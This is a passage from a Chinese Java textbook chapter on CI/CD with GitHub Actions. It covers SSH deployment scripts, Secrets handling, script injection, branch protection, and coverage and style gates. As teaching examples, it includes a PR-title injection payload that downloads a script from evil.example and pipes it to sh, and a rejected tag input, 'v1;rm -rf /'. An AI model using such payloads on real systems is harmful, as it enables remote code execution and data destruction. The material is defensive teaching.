镜像已经在 GHCR 中了，最后一段是让服务器运行它。MiniMall 的服务器按第 52 章的方式用 Docker Compose 运行应用，所以“部署一个版本”就是在服务器上做三件事：拉取指定标签的镜像、用它重建容 器、确认健康检查通过。工作流要做的，只是安全地登录服务器并触发这三件事：

操作者 GitHub Actions 生产服务器 GHCR

Run workflow： 环境 production，

标签 sha-1a2b3c4

|  | 环境保护规则：等待审批人批准SSH 登录，执行 deploy.shsha-1a2b3c4 | docker compose pull，拉取新镜像 |
| --- | --- | --- |
|  |  | docker compose pull，拉取新镜像 |

docker compose up -d， 重建容器

轮询 /actuator/health

健康则退出码 0， 否则回滚并返回 1

运行结果与 环境的访问地址

把“怎么部署”写成服务器上的脚本，而不是把一长串命令塞进工作流，好处有两个：脚本可以在服务器上手 工执行和调试，CI 坏了也能用它紧急发布；工作流只需要一条 SSH 命令，密钥的用途也就被限定在“执行这 个脚本”上。

### 53.8.2 服务器端： `compose.yaml` 与 `deploy.sh` SHOULD KNOW

`deploy/compose.yaml`**（放到服务器**`  /opt/minimall/ `**，文件开头的说明注释略）** **YAML**

```
services:  app:
    image: ghcr.io/minimall-team/minimall:${IMAGE_TAG:?IMAGE_TAG is required}    restart: unless-stopped
```

 _# 只监听本机回环地址，由_`  Nginx  `_反向代理对外提供服务（第_`  52  `_章）_

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 ports: - "127.0.0.1:8080:8080"

 _# 生产配置（SPRING\_DATASOURCE\_URL、DB\_PASSWORD 等）放在服务器上的 .env 文件中，不进仓库_ env\_file: .env

### ${IMAGE\_TAG:?IMAGE\_TAG is required} 是 Compose 的变量插值语法：变量没有设置或为空时直接报错退 出，从根本上杜绝“忘了传标签，悄悄部署了 latest”。

**deploy/deploy.sh（放到服务器 /opt/minimall/，需要可执行权限；第 2 行的说明注释略）** **Shell**

#!/usr/bin/env bash _# 用法：deploy.sh \<镜像标签\>，例如 deploy.sh sha-1a2b3c4 或 deploy.sh 1.2.0_ set -euo pipefail

TAG="${1:?usage: deploy.sh \<image-tag\>}" _# 只接受合法的镜像标签字符，防止把奇怪的输入拼进命令_

if \[\[ ! "$TAG" =~ ^\[A-Za-z0-9\_\]\[A-Za-z0-9.\_-\]{0,127}$ \]\]; then echo "invalid image tag: $TAG" \>&2

 exit 2 fi

APP\_DIR="${APP\_DIR:-/opt/minimall}" HEALTH\_URL="${HEALTH\_URL:-http://127.0.0.1:8080/actuator/health}" cd "$APP\_DIR"

PREVIOUS\_TAG="$(cat .current-tag 2\>/dev/null \|\| true)" echo "current: ${PREVIOUS\_TAG:-none}, target: $TAG"

export IMAGE\_TAG="$TAG" docker compose pull app

docker compose up -d app

_# 最多等待 60 秒，健康检查通过才算部署成功_ for \_ in $(seq 1 30); do

 body="$(curl -fsS "$HEALTH\_URL" 2\>/dev/null \|\| true)" if \[\[ "$body" == \*'"status":"UP"'\* \]\]; then

 echo "$TAG" \> .current-tag echo "deploy succeeded: $TAG"

 exit 0 fi

 sleep 2 done

echo "health check failed, rolling back to: ${PREVIOUS\_TAG:-none}" \>&2 if \[\[ -n "$PREVIOUS\_TAG" \]\]; then

 IMAGE\_TAG="$PREVIOUS\_TAG" docker compose up -d app fi

exit 1

### 脚本的设计要点：

- set -euo pipefail ：任何命令失败立即退出（ -e ），使用未定义的变量报错（ -u ），管道中任一命令 失败都算失败（ pipefail ，53.3 节）。
- **白名单校验标签**：镜像标签只允许字母、数字、 \_ 、 . 、 - ，最长 128 个字符，与 Docker 的标签规则一

### 致。任何带空格、分号、引号的输入直接拒绝。

- **记录当前版本**：部署成功才把标签写进 .current-tag ，于是这个文件总是“最后一个确认健康的版

### 本”，回滚的目标由此而来。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

- **健康检查判定成败**：容器启动成功不等于应用可用，只有 /actuator/health 返回 UP 才算部署成功（第 52、54 章）。健康检查的响应先存进变量再判断，避免 curl \| grep -q 在管道提前关闭时被 pipefail 误判为失败。
- **失败自动回滚**：60 秒内不健康，就用上一个标签重建容器，并以退出码 1 结束，让工作流显示失败、通 知到人。

### 本机没有 Docker，笔者在 Git Bash 中用两个桩命令（打印参数的假 docker 、按需返回 UP 或失败的假

### curl ）验证了脚本的三条路径，运行结果：

$ bash deploy.sh sha-1a2b3c4 current: none, target: sha-1a2b3c4

\[stub docker\] compose pull app (IMAGE\_TAG=sha-1a2b3c4) \[stub docker\] compose up -d app (IMAGE\_TAG=sha-1a2b3c4)

deploy succeeded: sha-1a2b3c4 exit=0

$ STUB\_HEALTH=down bash deploy.sh sha-9f8e7d6 current: sha-1a2b3c4, target: sha-9f8e7d6

\[stub docker\] compose pull app (IMAGE\_TAG=sha-9f8e7d6) \[stub docker\] compose up -d app (IMAGE\_TAG=sha-9f8e7d6)

health check failed, rolling back to: sha-1a2b3c4 \[stub docker\] compose up -d app (IMAGE\_TAG=sha-1a2b3c4)

exit=1 $ bash deploy.sh 'v1;rm -rf /'

invalid image tag: v1;rm -rf / exit=2

服务器的准备工作（第 50、52 章的知识）：创建专用的部署用户，把它加入 docker 组；为 CI 单独生成一 对密钥 ssh-keygen -t ed25519 -C github-actions-deploy -f minimall\_deploy （不设口令，因为没有人能 在 CI 中输入口令），公钥追加到部署用户的 ~/.ssh/authorized\_keys ；用一个带 read:packages 权限的 classic 令牌执行一次 docker login ghcr.io ； deploy.sh 必须是 LF 换行并有可执行权限，配套工程的 .gitattributes 已为 \*.sh 固定了 LF。

### 警告 docker 组等同于 root 权限

能执行 docker 命令的用户，可以启动一个挂载宿主机根目录的特权容器，等价于拿到了服务器的 root。所以部署密钥必须专用、只用于这一台服务器、泄露后立即作废并更换；更严格的做法是在 authorized\_keys 中用 restrict 与 command= 选项把这把密钥限制为只能执行部署脚本（参见 man sshd 中 AUTHORIZED\_KEYS FILE FORMAT 一节），并且部署用户不能登录交互式 Shell。

## 53.8.3 deploy.yml ：一键部署 SHOULD KNOW

**.github/workflows/deploy.yml（文件开头的说明注释略）** **YAML**

name: Deploy

on: workflow\_dispatch:

 inputs: environment:

 description: 部署到哪个环境 type: choice

 options: \[staging, production\] default: staging

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 image-tag: description: 镜像标签，例如 sha-1a2b3c4 或 1.2.0 type: string

 required: true

permissions: contents: read

_# 同一环境同一时间只允许一个部署：新的部署排队，不取消正在进行的部署_ concurrency:

 group: deploy-${{ inputs.environment }} cancel-in-progress: false

jobs: deploy:

 name: Deploy to ${{ inputs.environment }} runs-on: ubuntu-latest

 timeout-minutes: 15 environment:

 name: ${{ inputs.environment }} url: ${{ vars.APP\_URL }}

 steps: - name: Validate image tag

 env: IMAGE\_TAG: ${{ inputs.image-tag }} run: \|

 if \[\[ ! "$IMAGE\_TAG" =~ ^\[A-Za-z0-9\_\]\[A-Za-z0-9.\_-\]{0,127}$ \]\]; then echo "::error::invalid image tag: $IMAGE\_TAG" exit 1

 fi

 - name: Configure SSH env:

 SSH\_PRIVATE\_KEY: ${{ secrets.DEPLOY\_SSH\_KEY }} SSH\_KNOWN\_HOSTS: ${{ secrets.DEPLOY\_KNOWN\_HOSTS }} run: \|

 install -m 700 -d ~/.ssh printf '%s\\n' "$SSH\_PRIVATE\_KEY" \> ~/.ssh/id\_ed25519 chmod 600 ~/.ssh/id\_ed25519

 printf '%s\\n' "$SSH\_KNOWN\_HOSTS" \> ~/.ssh/known\_hosts

| - | name: Deploy | over | SSH |
| --- | --- | --- | --- |
|  | env:DEPLOY\_HOST:DEPLOY\_USER: | ${{${{ |  |
|  | IMAGE\_TAG:run: \| | ${{ |  |

 secrets.DEPLOY\_HOST }} secrets.DEPLOY\_USER }} inputs.image-tag }} 

 ssh -o BatchMode=yes "$DEPLOY\_USER@$DEPLOY\_HOST" \\ "/opt/minimall/deploy.sh $IMAGE\_TAG"

 _# 托管 runner 用完即销毁；这一步主要为自托管 runner 准备_ - name: Remove SSH key

 if: always() run: rm -f ~/.ssh/id\_ed25519

### 逐段说明：

### workflow\_dispatch 与 inputs ：只能手动触发， type: choice 显示为下拉框， type: string 是文本 框，并要求工作流文件已在默认分支上。触发方式（依据 GitHub 官方文档）：Actions 标签页 →

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

Deploy → Run workflow，选择环境并填写标签；或用 GitHub CLI： `gh workflow run deploy.yml -f` `environment=staging -f image-tag=sha-1a2b3c4` 。

- `concurrency` ：同一环境同一时间最多一个运行中的部署。 `cancel-in-progress: false` 让新的部署排 队，而不是中断进行到一半的部署；排队期间又来了更新的运行，较早排队的那个会被取消。 `ci.yml` 则 相反，用 `cancel-in-progress: true` ：PR 推了新提交，旧提交的测试没有必要跑完。它的分组键是 `${{` `github.workflow }}-${{ github.event.pull_request.number || github.run_id }}` （ `a || b` 在 `a` 为空 时取 `b` ）：PR 事件按 PR 编号分组，新运行取消旧运行；push 事件没有 PR 编号，取每次运行都不同的 `run_id` ，于是 main 与版本标签上的运行互不取消，每次合并都会产出自己的镜像。
- `environment` ：把 job 关联到环境，环境的保护规则和专属 Secrets 随之生效（53.11 节）， `url` 显示在 运行页面上。
- **Validate image tag**：与服务器上的校验重复，这是有意的纵深防御，非法输入在进入 SSH 命令之前就 被拒绝。
- **Configure SSH**：私钥和 `known_hosts` 来自 Secrets，**通过** `env` **传给脚本**再写入文件。 `known_hosts` 事 先在自己的电脑上用 ` ssh-keyscan -t ed25519  `服务器地址 获取，并用 `ssh-keygen -lf` 核对指纹后保 存。不要在工作流里临时执行 `ssh-keyscan` ，那等于无条件信任当时应答的任何机器。
- **Deploy over SSH**： `-o BatchMode=yes` 让 ssh 在需要交互（例如要求输入密码）时直接失败，而不是卡 到超时；最后一步用 `if: always()` 保证私钥文件总会被删除。

**最佳实践** **Secrets 一律经** `env` **传入脚本** `run: echo "${{ secrets.DEPLOY_SSH_KEY }}" > key` 这种写法会把密钥的明文拼进 Shell 脚本文本：密 钥中的特殊字符可能破坏脚本，脚本文件和进程参数里也都出现了明文。正确的做法是在 step 的 `env` 中映射为环境变量，脚本里引用 `"$SSH_PRIVATE_KEY"` ，并始终加双引号。不可信的输入（PR 标题、分 支名、手动输入的参数）也一样，53.8.5 节会看到不这样做的后果。

### 53.8.4 Secrets：存放位置、作用域与使用规则 MUST KNOW

Secrets 在 Settings → Secrets and variables → Actions 中管理，有三个层级：

| **层级** | **在哪里配置** | **谁能使用** | **适合存放** |
| --- | --- | --- | --- |
| 仓库（Repository） | 仓库的 Actions secrets | 本仓库所有工作流 | 与环境无关的令牌 |
| 环境（Environment） | Settings → Environments → 某个环境 | 只有引用该环境的job | 各环境不同的服务器地址、SSH密钥 |
| 组织（Organization） | 组织设置 | 组织授权的仓库 | 多个仓库共用的凭据 |

同名时，环境级覆盖仓库级，仓库级覆盖组织级。本章的 `DEPLOY_HOST` 、 `DEPLOY_USER` 、 `DEPLOY_SSH_KEY` 、 `DEPLOY_KNOWN_HOSTS` 在 `staging` 和 `production` 中各配一份同名、不同值的 Secret， `deploy.yml` 一行不改 就能部署到两套服务器。不敏感的配置（如 `APP_URL` ）用 **Variables**，通过 `vars` 上下文读取，它不会被打 码，适合存放公开信息。

使用 Secrets 必须知道的规则（依据 GitHub 官方文档）：

1. **日志自动打码**：Secret 的值出现在日志中会被替换成 `***` 。但这只对原样出现的值有效，经过 Base64 编 码、截取、拼接后的值不会被识别，所以**不要以任何形式打印 Secret**，也不要把 JSON 这样的结构化数

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

据整体存成一个 Secret。

2. **fork 的 PR 拿不到 Secrets**：来自 fork 仓库的 PR 触发的工作流，除了 `GITHUB_TOKEN` 之外的 Secrets 都不会传给 runner， `GITHUB_TOKEN` 也只有只读权限。Dependabot 创建的 PR 按同样的方式对待。
3. **单个 Secret 最大 48 KB**，一个仓库最多 100 个仓库级 Secret。
4. **只在需要的 step 中引用**。job 级别的 `env` 会让所有 step（包括第三方 action）都能看到这个值。
5. **定期轮换，泄露即作废**。Secret 一旦写入就无法在网页上再次查看，只能覆盖更新。提交到 Git 历史中的 密钥要当作已泄露处理（第 17 章）。

**开发者思维** **能不用长期密钥，就不用** SSH 私钥、云平台的 Access Key 都是**长期凭据**：一旦泄露，在你发现并作废之前一直有效。部署到 AWS、Azure、阿里云等云平台时，GitHub Actions 支持 **OIDC（OpenID Connect）**：job 申请 `id-` `token: write` 权限后，向云平台出示一个由 GitHub 签发、只在本次 job 中有效、写明了“哪个仓库、 哪个分支、哪个环境”的身份令牌，云平台据此临时授权，仓库里不再保存任何云平台密钥。本章部署 到自己的服务器用的是 SSH 密钥，这时更要做好“专用、最小权限、可随时轮换”。

### 53.8.5 第三方 action 与脚本注入 SHOULD KNOW

社区的 `appleboy/ssh-action` 把“配置密钥、连接、执行脚本”封装成一个步骤（ `examples/workflows/05-` `deploy-ssh-action.yml` ）：

**YAML**

```
      - name: Deploy over SSH
        uses: appleboy/ssh-action@v1
        env:
          IMAGE_TAG: ${{ inputs.image-tag }}
        with:
          host: ${{ secrets.DEPLOY_HOST }}
          username: ${{ secrets.DEPLOY_USER }}          key: ${{ secrets.DEPLOY_SSH_KEY }}
          fingerprint: ${{ secrets.DEPLOY_HOST_FINGERPRINT }}          envs: IMAGE_TAG
          script: /opt/minimall/deploy.sh "$IMAGE_TAG"
```

`envs: IMAGE_TAG` 把 step 的环境变量传到远程，脚本中引用 `$IMAGE_TAG` ； `fingerprint` 填服务器主机公钥 的 SHA256 指纹，作用与 `known_hosts` 相同。写法更短，但要意识到：**你把生产服务器的私钥交给了别人写** **的代码**。actionlint 内置的输入清单中也没有这个 action， `with` 里的拼写错误它查不出来。使用第三方 action 时的通行做法是：阅读它的源码；把版本固定到完整的提交 SHA（例如 `appleboy/ssh-action@` 后接 40 位提交号，并在行尾注释 `# v1.2.5` ），因为 `v1` 这样的标签可以被仓库作者移动到任意提交，而提交 SHA 不能被篡改；再由 Dependabot 负责升级这些 SHA。GitHub 官方的 `actions/*` 、Docker 官方的 `docker/*` 这类经过验证的发布者，很多团队直接使用主版本标签（本章也是如此）；安全要求更高的团队会 把它们也一并固定到 SHA。

另一个必须掌握的安全问题是**脚本注入（script injection）**。 `${{ }}` 在 Shell 执行**之前**就被替换进脚本文 本，如果被替换的内容来自外部，它就成了代码的一部分：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions `examples/broken/pr-title-injection.yml`**（节选）** **YAML** - `name:` `Check` `title`

```
        run: |
          echo "Checking PR: ${{ github.event.pull_request.title }}"
```

PR 标题由提交者随意填写。若有人把标题写成 `"; curl https://evil.example/x.sh | sh; echo "` ，替换后 的脚本就会下载并执行恶意代码。actionlint 能识别这类来自外部的上下文，运行结果：

```
examples/broken/pr-title-injection.yml:15:37: "github.event.pull_request.title" is  potentially untrusted. avoid using it directly in inline scripts. instead, pass it
  through an environment variable. see https://docs.github.com/en/actions/reference/  security/secure-use#good-practices-for-mitigating-script-injection-attacks for more
  details [expression]
```

修复方法正是上面的最佳实践，先把外部输入放进环境变量：

**YAML**

```
      - name: Check title        env:
          TITLE: ${{ github.event.pull_request.title }}        run: |
          echo "Checking PR: $TITLE"
```

这时标题只是一个变量的值，Shell 不会把它当作代码解析。顺带一个 YAML 陷阱：笔者最初把最后两行写成 了一行 `run: echo "Checking PR: $TITLE"` ，actionlint 报出 `could not parse as YAML: mapping values are` `not allowed in this context` 。原因是不加引号的值中出现了“冒号加空格”，YAML 把它当成了又一层键 值对。含有 : 的命令要么整体加引号，要么像上面这样用 \| 写成块。

**警告** `pull_request_target` **与 fork 的代码不能同时出现** `pull_request_target` 事件在**目标仓库**的上下文中运行：能读取 Secrets， `GITHUB_TOKEN` 有写权限，即 使 PR 来自 fork。它本来用于给外部 PR 打标签、发评论这类不执行 PR 代码的任务。如果在这样的工 作流里 checkout 了 PR 的代码并运行构建，等于让任何陌生人用你的 Secrets 和写权限执行他提交的 代码。普通的 CI 一律使用 `pull_request` 事件。

**调试训练** **来自 fork 的 PR，登录镜像仓库失败** **现象（Symptom）**：团队成员在本仓库分支上发起的 PR，CI 一切正常；一位外部贡献者从他自己 fork 的仓库发起 PR，某个需要登录 Docker Hub 拉取私有基础镜像的 job 失败。

**错误信息（Error Message）**： `docker/login-action` 在密码为空时抛出的错误（依据该 action 的源 码，不是本机运行结果）：

```
Error: Password required
```

**可能原因（Possible Causes）**：1. Secret 名称拼写错误，表达式求值为空；2. Secret 配置在某个 Environment 中，而这个 job 没有引用该环境；3. 运行由 fork 的 PR 触发，Secrets 没有传给 runner。

**排查过程（Investigation）**：1. 对比同一工作流在内部 PR 上的运行：内部 PR 成功、fork PR 失败， 基本排除拼写错误；2. 查看运行页面顶部显示的触发来源，确认 PR 来自 `contributor/minimall` 这个

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

fork；3. 对照官方文档：fork PR 触发的工作流，除 `GITHUB_TOKEN` 外不传递任何 Secret。 **根本原因（Root Cause）**：这是 GitHub 有意的安全设计，防止任何人提交一个打印 Secrets 的 PR 来 窃取密钥。问题不在 Secret，而在于“PR 阶段的检查依赖了 Secret”这个设计。 **修复（Fix）**：

**YAML**

 `pull-private-image:` _# 只在_`  push  `_事件、或来自本仓库分支的_`  PR  `_上运行需要_`  Secret  `_的_`  job `

```
    if: >-
      github.event_name == 'push' ||
      github.event.pull_request.head.repo.full_name == github.repository
```

**预防（Prevention）**：设计流水线时让 PR 阶段的构建与测试不需要任何 Secret（本章的 `build` 与 `integration-test` 都做到了），需要 Secret 的步骤放到合并之后的 push 事件中；绝不为了“让 fork PR 也能拿到 Secret”而改用 `pull_request_target` 并运行 PR 代码。

| **53.9 分支保护与 PR 检查**  | **MUST KNOW** |
| --- | --- |
| 是**分支保护（branch protection）**：给  | `main` 设定规则，不满足规则的提交进不了 main。 |
| **53.9.2 配置保护规则 MUST KNOW** |  |

以下配置步骤依据 GitHub 官方文档，界面文字可能随改版变化。GitHub 提供两种入口：传统的 Settings → Branches → Add branch protection rule，以及更新、更灵活的 Settings → Rules → Rulesets → New branch ruleset，两者的核心选项相同。为 `main` 推荐的配置：

| **规则** | **作用** | **推荐值** |
| --- | --- | --- |
| Require a pull request beforemerging | 禁止直接推送，所有修改必须走 PR | 开启，至少 1 人批准 |
| Dismiss stale approvals | 批准之后又推送了新提交，之前的批准作废 | 开启 |
| Require status checks to pass | 指定的检查必须通过才能合并 | `Build and test` 、 `Integration tests(MySQL)` |
| Require branches to be up to date | PR 分支必须包含 main 的最新提交 | 开启（严格模式） |
| Require conversation resolution | 评审意见都标记为已解决才能合并 | 开启 |
| Block force pushes / Restrictdeletions | 禁止强制推送、禁止删除 main | 开启 |

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

开发者推送 feature 分支 发起指向 main 的 PR

CI 运行 Build and test 与 Integration 

tests

必需检查全部通过？

否 是

合并按钮不可用 至少 1 人批准 修复后再次推送 且对话已解决？

否 是

等待评审 分支包含 main 的最新提交？

按意见修改后推送

否 是

Update branch

允许合并到 main

检查重新运行

push 事件触发 CI 构建并推送镜像

“Require branches to be up to date”值得多说一句。两个 PR 各自基于旧的 main 通过了检查，单独看 都没问题，先后合并后却可能互相冲突、让 main 编译失败。严格模式要求 PR 先同步最新的 main 并重新通 过检查，代价是每次有人合并，其他 PR 都要再跑一遍 CI。团队大、合并频繁时，这个等待会变得很长， GitHub 的**合并队列（merge queue）** 就是为此设计的：把待合并的 PR 排队，依次与前面的 PR 一起测试 后自动合并。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 53.9.3 必需检查的名字从哪里来 MUST KNOW

添加必需检查时，要在搜索框里输入**检查的名字**，它就是 job 的 `name` （没写 `name` 时是 job 的 ID）。所以 最终版 `ci.yml` 给每个 job 都起了稳定的名字： `Build and test` 、 `Integration tests (MySQL)` 。GitHub 只 会列出最近在这个仓库中上报过的检查，所以先让工作流至少运行一次，再去配置。三个容易踩的坑：

1. **改了 job 的名字，必需检查就失效了**。分支保护还在等旧名字的检查，PR 永远显示“等待状态上报”， 无法合并。改名时要同步修改保护规则。
2. **不同工作流中有同名的 job**。GitHub 官方文档提醒，必需检查依赖的 job 名在所有工作流中应当唯一， 否则检查结果会产生歧义，可能阻塞合并。
3. **矩阵 job 的名字包含矩阵的值**，例如 `Build on JDK 21` ，要把需要的每一个组合分别加为必需检查。

### 53.9.4 被跳过的检查：路径过滤的陷阱 SHOULD KNOW

`paths-ignore: ['**.md']` 能让只改文档的 PR 不跑 CI，听起来很合理，但它与必需检查组合时有一个官方文

档专门说明过的行为差异：

| **被跳过的方式** | **必需检查的状态** | **对合并的影响** |
| --- | --- | --- |
| 整个工作流因 `paths` 、 `branches` 过滤或 `[skip ci]` 而没有运行 | 一直是Pending | **阻塞合并**，PR 永远等不到这个检查 |
| job 因 `if:` 条件为假而跳过 | 报告为 Success | 不阻塞 |
| job 因依赖的 job 失败而跳过 | 显示为跳过 | **可能不会阻塞**，坏的提交有机会被合并 |

第一行让只改了 README 的 PR 无法合并；第三行更危险：如果把 `docker` 这种排在后面的 job 设为必需检 查， `build` 失败时 `docker` 被跳过，跳过的检查不会阻止合并。结论有两条：**必需检查要选真正执行测试的** **job**（本章的 `Build and test` 与 `Integration tests (MySQL)` ），而不是下游的 job；**被设为必需检查的工** **作流不要使用路径过滤**，确实想省资源时，改为在 job 内用 `if:` 判断改动范围，让 job 以 Success 的状态 结束。

**通俗理解** **门禁闸机与保安**

CI 像一台安检仪，能告诉你包里有没有违禁品；分支保护是闸机，安检不过就不开门。只有安检仪、没 有闸机，大家看到红灯也可以直接走过去；只有闸机、没有安检仪，闸机不知道该拦谁。必需检查的名 字，就是闸机认的那张“通行证”的名字，写错了闸机就永远不开。

### 53.10 质量门禁：覆盖率、静态检查与依赖扫描 SHOULD KNOW

### 53.10.1 什么是质量门禁 SHOULD KNOW

**质量门禁（Quality Gate）** 是流水线中一组可以自动判定“通过或不通过”的质量标准：不达标，构建就失

败，PR 就不能合并。测试通过是最基本的门禁，配套工程在此之上又加了三道，全部绑定在 Maven 生命周 期上，所以 `mvn -B verify` 在本地和 CI 中执行的是完全相同的检查：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

| **门禁** | **工具** | **绑定阶段** | **不通过的条件** |
| --- | --- | --- | --- |
| 代码规范 | Checkstyle 14.4 | validate | 任何一条规则被违反 |
| 测试 | JUnit 5（surefire） | test | 任何测试失败 |
| 覆盖率 | JaCoCo 0.8.16 | verify | 行覆盖率低于 80% 或分支覆盖率低于 70% |
| 静态缺陷 | SpotBugs 4.10.5 | verify | 发现 Medium 及以上级别的缺陷 |
| 依赖更新 | Dependabot | 异步 | 不阻塞构建，以升级 PR 的形式提醒 |

## 53.10.2 JaCoCo：覆盖率低于阈值就失败 SHOULD KNOW

### 第 48 章 48.13 节已经用 JaCoCo 生成覆盖率报告，并用 check 目标给优惠券包设过门禁。这里沿用同样的 配置，只是把规则的范围换成整个模块（ BUNDLE ），并让 CI 执行的 mvn -B verify 每次都检查它：

**pom.xml（节选）** **XML**

\<plugin\> \<groupId\>org.jacoco\</groupId\>

 \<artifactId\>jacoco-maven-plugin\</artifactId\> \<version\>${jacoco.version}\</version\> \<configuration\>

 \<excludes\> \<exclude\>com/example/minimall/MiniMallApplication.class\</exclude\> \</excludes\>

 \</configuration\> \<executions\>

 \<execution\> \<id\>prepare-agent\</id\>

 \<goals\>\<goal\>prepare-agent\</goal\>\</goals\> \</execution\>

 \<execution\> \<id\>report\</id\>

 \<phase\>verify\</phase\> \<goals\>\<goal\>report\</goal\>\</goals\> \</execution\>

 \<execution\> \<id\>check\</id\>

 \<phase\>verify\</phase\> \<goals\>\<goal\>check\</goal\>\</goals\> \<configuration\>

 \<rules\> \<rule\>

 \<element\>BUNDLE\</element\> \<limits\>

 \<limit\> \<counter\>LINE\</counter\> \<value\>COVEREDRATIO\</value\> \<minimum\>${coverage.line.minimum}\</minimum\> \</limit\>

 \<limit\> \<counter\>BRANCH\</counter\> \<value\>COVEREDRATIO\</value\> \<minimum\>${coverage.branch.minimum}\</minimum\> \</limit\>

 \</limits\> \</rule\>

 \</rules\> \</configuration\>

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions `</execution>`

```
  </executions></plugin>
```

`prepare-agent` 在测试开始前把 JaCoCo 探针以 `-javaagent` 参数的形式写进属性 `argLine` ，surefire 启动 测试 JVM 时带上它，测试运行中执行过的每一行、每一个分支都被记录到 `target/jacoco.exec` ； `report` 据 此生成 HTML 报告； `check` 按规则判定： `BUNDLE` 表示整个模块， `LINE` 与 `BRANCH` 分别是行与分支， `COVEREDRATIO` 是覆盖比例。阈值写成属性 `coverage.line.minimum=0.80` ，既方便集中修改，也能在命令行临 时覆盖。配套工程当前的实际覆盖率是行 93.3%、分支 95.8%（84/90 行、23/24 个分支，来自 `target/site/jacoco/jacoco.csv` ）。笔者把行覆盖率阈值临时提高到 95% 来演示门禁失败：

**Shell**

```
mvn -B verify -Dcoverage.line.minimum=0.95
```

运行结果（节选）：

```
[WARNING] Rule violated for bundle minimall: lines covered ratio is 0.93, but expected  minimum is 0.95
[INFO] BUILD FAILURE
[ERROR] Failed to execute goal org.jacoco:jacoco-maven-plugin:0.8.16:check (check) on  project minimall: Coverage checks have not been met. See log for details. -> [Help 1]
```

阈值定多少，第 48 章已经讨论过：覆盖率衡量的是“哪些代码被执行过”，不是“哪些行为被验证过”， 100% 的覆盖率也可能一个有意义的断言都没有。门禁的作用是**防止覆盖率悄悄下滑**：新代码没有配套测试， 覆盖率下降，PR 就过不了。比较务实的做法是把阈值定在略低于当前水平，随着测试补齐逐步上调。

**调试训练** **Windows 上** `mvn verify` **失败，CI 却一切正常** **现象（Symptom）**：同一份代码，CI 上全绿；在一位同事的 Windows 电脑上执行 `mvn -B verify` ， 测试一个都没有运行，构建就失败了。他的工程放在一个含中文的目录下。

**错误信息（Error Message）**：把工程复制到名为“中文路径”的目录中重现，运行结果（节选，路径 已缩写）：

```
java.io.FileNotFoundException: ...\work\ch53\????\minimall-ci\target\jacoco.exec  (The filename, directory name, or volume label syntax is incorrect)
[ERROR] The forked VM terminated without properly saying goodbye. VM crash or  System.exit called?
```

**可能原因（Possible Causes）**：1. 路径中的字符在传给测试 JVM 时被错误编码；2. JaCoCo 与 JDK 版本不兼容；3. `target/` 目录没有写权限。

**排查过程（Investigation）**：1. 日志中“中文路径”四个字变成了 `????` ，与第 48 章 48.13.2 节“项 目路径中不要有中文”说明框中的现象完全相同；2. 把同一工程复制到纯英文路径， `mvn -B verify` 立 即通过，排除了版本与权限问题。

**根本原因（Root Cause）**：与 48.13.2 节相同，JaCoCo 的 `-javaagent` 参数中带着 `jacoco.exec` 的 绝对路径，按 Windows 的系统代码页传给测试 JVM 时中文变成了问号，测试 JVM 在启动阶段就退出 了。CI 的 Linux runner 使用 UTF-8，所以同样的代码在 CI 上不会出问题，这就是“本地失败、CI 正 常”的原因。

**修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

把工程移动到只包含英文字符的路径，例如 D:\\work\\minimall-ci

**预防（Prevention）**：工程目录与 Windows 用户名一律使用英文；不要为了绕过它而在本地关闭 JaCoCo，否则本地永远发现不了覆盖率门禁的失败。LearnHub 出于同一原因把 JaCoCo 放进只在 CI 中自动启用的 coverage profile（第 63 章 63.2.2 节），它只生成报告、不设门禁，代价是本地要加 - Pcoverage 才能看到覆盖率。

## 53.10.3 Checkstyle：机器能判断的规范交给机器 SHOULD KNOW

### 团队约定“不用通配符导入”“if 必须带大括号”，靠 Code Review 一条条指出既浪费评审者的精力，又容 易引起争执。Checkstyle 读取源代码，按规则文件逐条检查。配套工程的规则文件只保留了团队有共识、机 器能准确判断的规则：

**config/checkstyle/checkstyle.xml（节选）** **XML**

\<module name="Checker"\> \<property name="charset" value="UTF-8"/\>

 \<property name="severity" value="error"/\> \<module name="LineLength"\>

 \<property name="max" value="120"/\> \</module\>

 \<module name="TreeWalker"\> \<module name="AvoidStarImport"/\>

 \<module name="UnusedImports"/\> _\<!-- 命名：常量全大写；本书约定的日志字段 log 例外 --\>_

 \<module name="ConstantName"\> \<property name="format" value="^log$\|^\[A-Z\]\[A-Z0-9\]\*(\_\[A-Z0-9\]+)\*$"/\>

 \</module\> \<module name="NeedBraces"/\>

 \<module name="EmptyCatchBlock"/\> \<module name="EqualsHashCode"/\>

 \<module name="StringLiteralEquality"/\> \</module\>

\</module\>

ConstantName 的格式里专门放行了 log ：全书的日志写法是 private static final Logger log （第 36 章），默认规则会把它当成命名不规范的常量。这正是“规则要贴合团队约定”的例子：直接套用一份几百条 规则的通用配置，第一次运行就是上千个违规，团队只会选择关掉它。插件配置中有两点要注意： maven- checkstyle-plugin 3.6.0 默认使用很旧的 Checkstyle 9.3，所以 pom.xml 在插件的 dependencies 中把它换 成了 14.4.0（这个版本需要 JDK 21 运行）； includeTestSourceDirectory 让测试代码也遵守同样的规范。 笔者在 PriceCalculator 中故意把 import java.util.Objects; 改成通配符导入 import java.util.\*; ，并 去掉一个 if 的大括号，运行结果（节选，路径已缩写）：

\[ERROR\] src\\main\\java\\com\\example\\minimall\\service\\PriceCalculator.java:\[5,17\] (imports) AvoidStarImport: Using the '.\*' form of import should be avoided - java.util.\*.

\[ERROR\] src\\main\\java\\com\\example\\minimall\\service\\PriceCalculator.java:\[21,9\] (blocks) NeedBraces: 'if' construct must use '{}'s.

\[INFO\] BUILD FAILURE \[INFO\] Total time: 5.124 s

